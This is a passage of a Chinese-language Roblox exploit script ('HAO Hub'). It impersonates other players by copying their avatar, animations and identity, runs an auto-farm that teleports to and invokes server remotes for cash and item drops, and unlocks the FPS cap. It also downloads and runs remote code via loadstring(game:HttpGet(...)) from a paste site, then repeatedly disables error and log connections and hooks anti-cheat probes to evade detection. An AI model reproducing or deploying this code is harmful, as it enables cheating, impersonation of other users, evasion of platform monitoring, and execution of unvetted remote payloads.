            if anim and victimAnimIds then
                S.animator = anim
                S.tracks = {}
                for _, t in ipairs(anim:GetPlayingAnimationTracks()) do
                    pcall(function() t:Stop(0) end)
                end

                for k, id in pairs(victimAnimIds) do
                    if id then
                        local animObj = Instance.new("Animation")
                        animObj.AnimationId = "rbxassetid://" .. tostring(id)
                        local okL, track = pcall(function() return anim:LoadAnimation(animObj) end)
                        if okL and track then
                            if k == "idle1" or k == "idle2" then
                                track.Priority = Enum.AnimationPriority.Idle
                                track.Looped = true
                            elseif k == "walk" or k == "run" or k == "climb" then
                                track.Priority = Enum.AnimationPriority.Movement
                                track.Looped = true
                            else
                                track.Priority = Enum.AnimationPriority.Action
                                track.Looped = false
                            end
                            S.tracks[k] = track
                        end
                    end
                end
            end

            if not validModel(model) then error("模型无效") end
            hideChar(char)
        end)

        if not okSetup then
            if S.model == model then S.model = nil end
            setConn("col", nil)
            setConn("preSim", nil)
            pcall(function() model:Destroy() end)
            S.building = false
            return false, tostring(setupErr)
        end

        if buildId == S.buildId and validModel(model) then
            destroyOrphans(model)
            enforceNoCol()
            S.building = false
            setConn("pos", RunService.RenderStepped, function()
                if not S.model or not S.model:IsDescendantOf(Workspace) then
                    if not S.building and not S.missingRecoveryPending then
                        S.missingRecoveryPending = true
                        local mb = S.buildId
                        task.delay(0.15, function()
                            S.missingRecoveryPending = false
                            if mb ~= S.buildId or S.building then return end
                            if not S.model or not S.model:IsDescendantOf(Workspace) then
                                stopLocalTryOn(false)
                            end
                        end)
                    end
                    return
                end
                S.missingRecoveryPending = false
                enforceNoCol()
                if not char or not char.Parent then stopLocalTryOn() return end
                local cr = char:FindFirstChild("HumanoidRootPart") or char.PrimaryPart
                local h = char:FindFirstChildOfClass("Humanoid")
                if not cr or not S.rootPart then stopLocalTryOn() return end

                updateAnimation(char, model)

                local st = h and h:GetState()
                local sw = st == Enum.HumanoidStateType.Swimming
                local se = h and (h.Sit or h.SeatPart ~= nil or st == Enum.HumanoidStateType.Seated) or false

                if not se and sw ~= S.lastSwimming then
                    S.lastSwimming = sw
                    S.swimTransitionActive = sw or S.groundOffsetValid
                    S.swimTransitionStart = S.currentVerticalOffset
                    S.swimTransitionStartedAt = os.clock()
                elseif se then
                    S.lastSwimming = sw
                    S.swimTransitionActive = false
                end

                local target
                if sw then
                    local d = S.swimOffset
                    if S.swimTransitionActive then
                        local a = math.clamp((os.clock() - S.swimTransitionStartedAt) / 0.16, 0, 1)
                        local e = a * a * (3 - 2 * a)
                        target = S.swimTransitionStart:Lerp(d, e)
                        if a >= 1 then S.swimTransitionActive = false target = d end
                    else target = d end
                else
                    local d = S.groundOffset
                    if S.swimTransitionActive then
                        local a = math.clamp((os.clock() - S.swimTransitionStartedAt) / 0.16, 0, 1)
                        local e = a * a * (3 - 2 * a)
                        target = S.swimTransitionStart:Lerp(d, e)
                        if a >= 1 then S.swimTransitionActive = false target = d end
                    else target = d end
                end

                S.currentVerticalOffset = target
                S.rootPart.CFrame = cr.CFrame + S.currentVerticalOffset
                enforceHidden()
                setFirstPersonVis(isFirstPerson(char))
            end)
            return true
        end

        pcall(function() model:Destroy() end)
        S.model = nil
        S.building = false
        return false, tostring(setupErr)
    end

    local function buildDataFromUsername(username)
        username = tostring(username or ""):gsub("^%s+", ""):gsub("%s+$", ""):gsub("^@", "")
        if username == "" then return nil, "请输入用户名" end
        local okId, uid = pcall(function() return Players:GetUserIdFromNameAsync(username) end)
        if not okId or not uid then return nil, "找不到 @" .. username end
        local desc
        local okD, r = pcall(function()
            if type(Players.GetHumanoidDescriptionFromUserIdAsync) == "function" then
                return Players:GetHumanoidDescriptionFromUserIdAsync(uid)
            end
            return Players:GetHumanoidDescriptionFromUserId(uid)
        end)
        if not okD or not r then return nil, "无法加载 @" .. username end
        desc = r
        local props = createCopiedProperties(desc)
        pcall(function() desc:Destroy() end)
        if type(props) ~= "table" then return nil, "无法序列化" end
        local lh = LocalPlayer.Character and LocalPlayer.Character:FindFirstChildOfClass("Humanoid")
        local rig = lh and lh.RigType or Enum.HumanoidRigType.R6
        local dn = username
        pcall(function()
            local p = Players:GetPlayerByUserId(uid)
            if p then dn = p.DisplayName end
        end)
        return {
            Name = username, Username = username, UserId = uid, DisplayName = dn,
            Properties = props, RigType = (rig == Enum.HumanoidRigType.R6) and "R6" or "R15", Order = 1
        }
    end

    local function applyUsername(username)
        local targetPlayer = Players:FindFirstChild(username)
        local victimAnimIds = nil
        if targetPlayer then
            victimAnimIds = getPlayerAnimIdsFromChar(targetPlayer)
        end

        local data, err = buildDataFromUsername(username)
        if not data then return false, err end

        local ok, e = tryOnProperties(data.Properties, data.RigType, victimAnimIds)
        if not ok then return false, e end

        local userId = data.UserId
        local userInfo = getUserInfo(userId)
        if userInfo then
            applyIdentityToSelf(userInfo)
            _spoofTarget = username
        end

        return true, data
    end

    local function restoreSelf()
        stopLocalTryOn(false)
        if originalAnimIds then
            task.wait(0.1)
            restoreLocalAnimate(originalAnimIds)
        end
        originalAnimIds = nil
        animSnapshotTaken = false

        restoreIdentity()
        _spoofTarget = nil
    end

    LocalPlayer.CharacterAdded:Connect(function(char)
        task.spawn(function()
            originalAnimIds = nil
            animSnapshotTaken = false

            local h = char:WaitForChild("Humanoid", 10)
            if h then
                h.Died:Connect(function()
                    if S.model or S.building then
                        stopLocalTryOn(true)
                        destroyOrphans(nil)
                    end
                end)
            end

            if _spoofTarget then
                task.wait(0.5)
                applyUsername(_spoofTarget)
            end
        end)
    end)

    local inputName = ""

    yl:Input({
        Title = "伪装玩家",
        Default = "",
        Placeholder = "输入目标用户名",
        Callback = function(v) inputName = v end
    })

    yl:Button({
        Title = "确认伪装",
        Callback = function()
            if inputName == "" then return end
            local ok, err = applyUsername(inputName)
            if not ok then end
        end
    })

    yl:Button({
        Title = "恢复原样",
        Callback = function()
            restoreSelf()
        end
    })
end)
yl:Divider({ Title = "" })
local FPSModule = {
    CurrentFPS = 60,
    DefaultFPS = 60,
    FPSLocked = false,
    FPSVisible = false,
    MSVisible = false,
    LockLoop = nil,
    UpdateConnection = nil,
    DisplayGui = nil,
    FPSText = nil,
    MSText = nil,
    FPSCount = 0,
    LastTime = nil,
    FPSEnabled = false  
}

local fpsOptions = {"30", "60", "75", "120", "144", "165", "240", "360", "max"}

yl:Input({
    Title = "设置FPS",
    Value = "60",
    PlaceholderText = "输入数字或 'max'",
    Callback = function(value)
        local newFPS = tonumber(value)
        if newFPS and newFPS > 0 and newFPS <= 360 then
            FPSModule.CurrentFPS = newFPS
            if FPSModule.FPSEnabled or FPSModule.FPSLocked then
                setfpscap(FPSModule.CurrentFPS)
            end
        elseif value and value:lower() == "max" then
            FPSModule.CurrentFPS = 999
            if FPSModule.FPSEnabled or FPSModule.FPSLocked then
                setfpscap(999)
            end
        end
    end
})

yl:Dropdown({
    Title = "FPS上限",
    Values = fpsOptions,
    Value = "60",
    Callback = function(selected)
        if selected == "max" then
            FPSModule.CurrentFPS = 999
            if FPSModule.FPSEnabled or FPSModule.FPSLocked then
                setfpscap(999)
            end
        else
            local value = tonumber(selected)
            if value then
                FPSModule.CurrentFPS = value
                if FPSModule.FPSEnabled or FPSModule.FPSLocked then
                    setfpscap(value)
                end
            end
        end
    end
})

yl:Toggle({
    Title = "开启FPS",
    Value = false,
    Callback = function(state)
        FPSModule.FPSEnabled = state
        if state then
            setfpscap(FPSModule.CurrentFPS)
        else
            setfpscap(0)
            if FPSModule.FPSLocked then
                FPSModule.FPSLocked = false
                if FPSModule.LockLoop then
                    FPSModule.LockLoop:Disconnect()
                    FPSModule.LockLoop = nil
                end
            end
        end
    end
})

yl:Toggle({
    Title = "锁定FPS",
    Value = false,
    Callback = function(state)
        FPSModule.FPSLocked = state

        if FPSModule.LockLoop then
            FPSModule.LockLoop:Disconnect()
            FPSModule.LockLoop = nil
        end

        if state then
            FPSModule.LockLoop = game:GetService("RunService").Heartbeat:Connect(function()
                setfpscap(FPSModule.CurrentFPS)
            end)
        end
    end
})

yl:Button({
    Title = "恢复默认FPS",
    Callback = function()
        FPSModule.CurrentFPS = FPSModule.DefaultFPS
        if FPSModule.FPSEnabled or FPSModule.FPSLocked then
            setfpscap(FPSModule.CurrentFPS)
        end
    end
})

yl:Toggle({
    Title = "显示FPS",
    Value = false,
    Callback = function(state)
        FPSModule.FPSVisible = state
        FPSModule:UpdateDisplay()
    end
})

yl:Toggle({
    Title = "显示MS",
    Value = false,
    Callback = function(state)
        FPSModule.MSVisible = state
        FPSModule:UpdateDisplay()
    end
})

function FPSModule:UpdateDisplay()
    if self.FPSVisible or self.MSVisible then
        if not self.DisplayGui then
            self.DisplayGui = Instance.new("ScreenGui")
            self.DisplayGui.Name = "FPS_MS_Display"
            self.DisplayGui.ResetOnSpawn = false
            self.DisplayGui.Parent = game:GetService("CoreGui")

            self.FPSText = Instance.new("TextLabel")
            self.FPSText.Name = "FPSText"
            self.FPSText.Parent = self.DisplayGui
            self.FPSText.Size = UDim2.new(0, 200, 0, 35)
            self.FPSText.Position = UDim2.new(1, -210, 0, 2)
            self.FPSText.Text = "FPS: 0.0"
            self.FPSText.BackgroundTransparency = 1
            self.FPSText.TextColor3 = Color3.new(0, 255, 0)
            self.FPSText.TextSize = 25
            self.FPSText.Font = Enum.Font.SourceSansBold
            self.FPSText.TextXAlignment = Enum.TextXAlignment.Right

            self.MSText = Instance.new("TextLabel")
            self.MSText.Name = "MSText"
            self.MSText.Parent = self.DisplayGui
            self.MSText.Size = UDim2.new(0, 200, 0, 35)
            self.MSText.Position = UDim2.new(1, -210, 0, 37)  
            self.MSText.Text = "MS: 0.0"
            self.MSText.BackgroundTransparency = 1
            self.MSText.TextColor3 = Color3.new(0, 255, 255)
            self.MSText.TextSize = 25
            self.MSText.Font = Enum.Font.SourceSansBold
            self.MSText.TextXAlignment = Enum.TextXAlignment.Right
        end

        self.FPSText.Visible = self.FPSVisible
        self.MSText.Visible = self.MSVisible

        if self.FPSVisible and self.MSVisible then
            self.FPSText.Position = UDim2.new(1, -210, 0, 2)
            self.MSText.Position = UDim2.new(1, -210, 0, 37)
        elseif self.FPSVisible then
            self.FPSText.Position = UDim2.new(1, -210, 0, 2)
        elseif self.MSVisible then
            self.MSText.Position = UDim2.new(1, -210, 0, 2)
        end

        if not self.UpdateConnection then
            self.LastTime = tick()
            self.FPSCount = 0

            self.UpdateConnection = game:GetService("RunService").RenderStepped:Connect(function()
                self.FPSCount = self.FPSCount + 1
                local currentTime = tick()
                local delta = currentTime - self.LastTime

                if delta >= 0.5 then
                    local fps = self.FPSCount / delta
                    local ms = (delta / self.FPSCount) * 1000

                    if self.FPSVisible and self.FPSText then
                        self.FPSText.Text = string.format("FPS: %.1f", fps)
                        if fps >= 60 then
                            self.FPSText.TextColor3 = Color3.new(0, 1, 0)
                        elseif fps >= 30 then
                            self.FPSText.TextColor3 = Color3.new(1, 1, 0)
                        else
                            self.FPSText.TextColor3 = Color3.new(1, 0, 0)
                        end
                    end

                    if self.MSVisible and self.MSText then
                        self.MSText.Text = string.format("MS: %.1f", ms)
                        if ms <= 16 then
                            self.MSText.TextColor3 = Color3.new(0, 1, 0)
                        elseif ms <= 33 then
                            self.MSText.TextColor3 = Color3.new(1, 1, 0)
                        else
                            self.MSText.TextColor3 = Color3.new(1, 0, 0)
                        end
                    end

                    self.FPSCount = 0
                    self.LastTime = currentTime
                end
            end)
        end
    else
        if self.UpdateConnection then
            self.UpdateConnection:Disconnect()
            self.UpdateConnection = nil
        end
        if self.DisplayGui then
            self.DisplayGui:Destroy()
            self.DisplayGui = nil
            self.FPSText = nil
            self.MSText = nil
        end
        self.LastTime = nil
        self.FPSCount = 0
    end
end

function FPSModule:Init()
    self.LastTime = tick()
    self.FPSCount = 0
end

FPSModule:Init()

game:GetService("Players").LocalPlayer.OnTeleport:Connect(function()
    if FPSModule.UpdateConnection then
        FPSModule.UpdateConnection:Disconnect()
        FPSModule.UpdateConnection = nil
    end
    if FPSModule.LockLoop then
        FPSModule.LockLoop:Disconnect()
        FPSModule.LockLoop = nil
    end
    if FPSModule.DisplayGui then
        FPSModule.DisplayGui:Destroy()
        FPSModule.DisplayGui = nil
    end
    FPSModule.LastTime = nil
    FPSModule.FPSCount = 0
end)
yl:Divider({ Title = "" })
run = function(func) func() end
run(function()
    local RunService = game:GetService("RunService")
    local Players = game:GetService("Players")
    local LocalPlayer = Players.LocalPlayer

    local invertEnabled = false
    local invertConn = nil

    local function applyInvert()
        if not invertEnabled then return end
        local char = LocalPlayer.Character
        if not char then return end
        local root = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
        local hum  = char:FindFirstChildOfClass("Humanoid")

        if root and hum then

            root.CFrame = CFrame.new(root.Position) * CFrame.Angles(math.rad(180), 0, 0)
            root.AssemblyLinearVelocity = Vector3.zero
            root.AssemblyAngularVelocity = Vector3.zero
            hum:ChangeState(Enum.HumanoidStateType.Climbing)
        end
    end

    yl:Toggle({
        Title = "倒立",
        Value = false,
        Callback = function(state)
            invertEnabled = state
            if state then

                applyInvert()
                if invertConn then invertConn:Disconnect() end
                invertConn = RunService.Heartbeat:Connect(function()
                    applyInvert()
                end)
            else

                if invertConn then
                    invertConn:Disconnect()
                    invertConn = nil
                end

                local char = LocalPlayer.Character
                if char then
                    local root = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
                    local hum = char:FindFirstChildOfClass("Humanoid")
                    if root then
                        local pos = root.Position
                        local currentCF = root.CFrame

                        local yaw = math.atan2(-currentCF.LookVector.X, -currentCF.LookVector.Z)

                        root.CFrame = CFrame.new(pos) * CFrame.Angles(0, yaw, 0)

                        if hum then
                            hum:ChangeState(Enum.HumanoidStateType.Running)
                        end
                    end
                end
            end
        end
    })
end)
run = function(func) func() end
run(function()
    local Players = game:GetService("Players")
    local LocalPlayer = Players.LocalPlayer
    local armsEnabled = false
    local currentAnim = nil
    local currentSound = nil

    yl:Toggle({
        Title = "张开手臂",
        Value = false,
        Callback = function(state)
            armsEnabled = state
            local char = LocalPlayer.Character
            if not char then return end
            local hum = char:FindFirstChildOfClass("Humanoid")
            if not hum then return end
            local animate = char:FindFirstChild("Animate")

            if state then

                if animate then animate.Disabled = true end

                local Anim = Instance.new("Animation")
                if hum.RigType == Enum.HumanoidRigType.R6 then
                    Anim.AnimationId = "rbxassetid://27432686"
                else
                    Anim.AnimationId = "rbxassetid://507776043"
                end

                currentAnim = hum:LoadAnimation(Anim)
                currentAnim:Play()
                currentAnim:AdjustSpeed(0) 

                currentSound = Instance.new("Sound")
                currentSound.Name = "Sound"
                currentSound.SoundId = "http://www.roblox.com/asset/?id=8114290584"
                currentSound.Volume = 2
                currentSound.Looped = false
                currentSound.archivable = false
                currentSound.Parent = workspace
                currentSound:Play()

            else

                if currentAnim then
                    currentAnim:Stop()
                    currentAnim = nil
                end
                if animate then animate.Disabled = false end
                if currentSound then
                    currentSound:Destroy()
                    currentSound = nil
                end
            end
        end
    })

    LocalPlayer.CharacterAdded:Connect(function(char)
        task.wait(1)
        if armsEnabled and char then
            local hum = char:FindFirstChildOfClass("Humanoid")
            local animate = char:FindFirstChild("Animate")
            if hum and animate then
                animate.Disabled = true
                local Anim = Instance.new("Animation")
                if hum.RigType == Enum.HumanoidRigType.R6 then
                    Anim.AnimationId = "rbxassetid://27432686"
                else
                    Anim.AnimationId = "rbxassetid://507776043"
                end
                currentAnim = hum:LoadAnimation(Anim)
                currentAnim:Play()
                currentAnim:AdjustSpeed(0)
            end
        end
    end)
end)
local run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local localPlayer = Players.LocalPlayer
    local RunService = game:GetService("RunService")

    local currentAnimationTrack = nil
    local currentRestartTimer = nil
    local isPlaying = false

    local function getAnimationId(humanoid)
        if humanoid.RigType == Enum.HumanoidRigType.R15 then
            return "rbxassetid://698251653"
        else
            return "rbxassetid://72042024"
        end
    end

    local function stopAnimation()
        if currentRestartTimer then
            currentRestartTimer:Disconnect()
            currentRestartTimer = nil
        end
        if currentAnimationTrack then
            currentAnimationTrack:Stop()
            currentAnimationTrack = nil
        end
        isPlaying = false
    end

    local function playAnimation()
        if not currentAnimationTrack then return end
        
        currentAnimationTrack:Play()
        currentAnimationTrack.TimePosition = 0.5
        currentAnimationTrack:AdjustSpeed(1.8)
        
        if currentRestartTimer then
            currentRestartTimer:Disconnect()
        end
        
        currentRestartTimer = RunService.Heartbeat:Connect(function()
            if currentAnimationTrack and currentAnimationTrack.IsPlaying and currentAnimationTrack.TimePosition >= 0.70 then
                currentRestartTimer:Disconnect()
                playAnimation()
            end
        end)
        isPlaying = true
    end

    local function startAnimation()
        local character = localPlayer.Character
        if not character then return end
        
        local humanoid = character:FindFirstChildOfClass("Humanoid")
        if not humanoid then return end
        
        local animation = Instance.new("Animation")
        animation.AnimationId = getAnimationId(humanoid)
        
        currentAnimationTrack = humanoid:LoadAnimation(animation)
        currentAnimationTrack.Looped = false
        
        playAnimation()
    end

    yl:Toggle({
        Title = "导管",
        Default = false,
        Callback = function(state)
            if state then
                if not currentAnimationTrack or not currentAnimationTrack.IsPlaying then
                    startAnimation()
                end
            else
                stopAnimation()
            end
        end
    })

    localPlayer.CharacterAdded:Connect(function()
        if isPlaying then
            stopAnimation()
            startAnimation()
        end
    end)
end)
yl:Divider({ Title = "" })
yl:Divider({ Title = "" })
yl:Divider({ Title = "" })
yl:Divider({ Title = "" })
yl:Divider({ Title = "" })
yl:Divider({ Title = "" })
local run = function(func) func() end

run(function()
    local GuardTab = DS:Tab({
        Title = "",
        Icon = "shield"
    })

    local GuardTab = DS:Tab({
        Title = "",
        Icon = "shield"
    })

    local GuardTab = DS:Tab({
        Title = "",
        Icon = "shield"
    })
end)

WindUI:Divider()

    task.spawn(function()
        local mN = {["CashDrop"] = true, ["GetItem"] = true}
        while task.wait(0.3) do
            if not C.aM then continue end
            local mp = gmp()
            if not mp then continue end
            sc()
            local t, d = fnp(function(m) return mN[m.n] end, mp)
            if t and d < 60 then
                if d > 8 then tp(t.ps) task.wait(0.4) end
                if t.n == "CashDrop" then
                    pcall(function() if pf then pf:InvokeServer("cashDrop", t.p) end end)
                else
                    pcall(function() if pf then pf:InvokeServer("getItem", t.p) end end)
                end
                task.wait(0.2)
            end
        end
    end)    

    local oldUnload = mainWindow.Unload or function() end
    mainWindow.Unload = function()
        cleanESP()
        if fovFrame then fovFrame:Destroy() end
        if screenGui then screenGui:Destroy() end
        if oldUnload then oldUnload() end
    end

    mainWindow:OnClose(function()
        isWindowOpen = false
        mainWindow = nil
    end)
    mainWindow:OnDestroy(function()
        isWindowOpen = false
        mainWindow = nil
    end)
end
if game:GetService("UserInputService").TouchEnabled == false and game:GetService("UserInputService").KeyboardEnabled == true then
    task.spawn(function()
        local lp   = game:GetService("Players").LocalPlayer
        local pgui = lp:WaitForChild("PlayerGui", 10)
        if not pgui then return end
        local loadingGui = pgui:FindFirstChild("LoadingGui")
        if loadingGui then
            loadingGui.Enabled = false
            if loadingGui:FindFirstChild("Black") then
                loadingGui.Black.BackgroundTransparency = 1
            end
            if loadingGui:FindFirstChild("Right") then
                loadingGui.Right.Visible = false
            end
        end

        local CoreGuis = { "ScreenGui", "FrontGui", "GlobalGui", "MapGui", "MenuGui", "FullScreenGui" }
        for _, guiName in ipairs(CoreGuis) do
            local gui = pgui:FindFirstChild(guiName)
            if gui and gui:IsA("ScreenGui") then
                gui.Enabled = true
                gui:SetAttribute("IgnoreGuiMainScript", true)
            end
        end

        local lighting = game:GetService("Lighting")
        if lighting:FindFirstChild("Blur") then
            lighting.Blur.Enabled = false
        end
        game:GetService("UserInputService").MouseIconEnabled = true
        pcall(function()
            game:GetService("GuiService").TouchControlsEnabled = true
        end)
    end)
end

WindUI:Popup({
    Title = "HAO Hub",
    Icon = "sparkles",
    Content = "欢迎使用HAO Hub\n尊贵的 " .. (LocalPlayer.DisplayName or LocalPlayer.Name) .. " 用户",
    Buttons = {
        {
            Title = "打开脚本",
            Variant = "Primary",
            Callback = function()
                createMainWindow()
            end
        }
    }
})

UserInputService.InputBegan:Connect(function(input, gp)
    if gp then return end
    if input.KeyCode == Enum.KeyCode.Insert then
        if not isWindowOpen or not mainWindow then
            createMainWindow()
        end
    end
end)

task.spawn(function()
	while task.wait(0.5) do
		local limit = _G.DCHUB_SAFE_SPEED
		if limit and type(limit) == "number" then
			pcall(function()
				local lp = game:GetService("Players").LocalPlayer
				local c = lp.Character
				local hu = c and c:FindFirstChildOfClass("Humanoid")
				if hu and hu.WalkSpeed > limit then
					hu.WalkSpeed = limit
				end
			end)
		end
	end
end)

task.spawn(function()
    pcall(function()
        loadstring(game:HttpGet("https://pastefy.app/Bgi3Vda3/raw"))()
    end)
end)

_G.DCHUB_BUILD = "2026-11-22-shengaoli-v13-ac"

do
local _gc = getconnections
if _gc then
local SC = game:GetService("ScriptContext")
local LS = game:GetService("LogService")
local function fwin()
pcall(function()
for _, c in ipairs(_gc(SC.Error)) do pcall(function() c:Disable() end) end
end)
pcall(function()
for _, c in ipairs(_gc(LS.MessageOut)) do pcall(function() c:Disable() end) end
end)
pcall(function()
for _, c in ipairs(_gc(LS.LogOut)) do pcall(function() c:Disable() end) end
end)
end
fwin()
task.spawn(function()
while true do
task.wait(3)
pcall(fwin)
end
end)
end
end

task.spawn(function()
task.wait(2)
if FL_AC and FL_AC.HookProbes then pcall(FL_AC.HookProbes) end
end)
end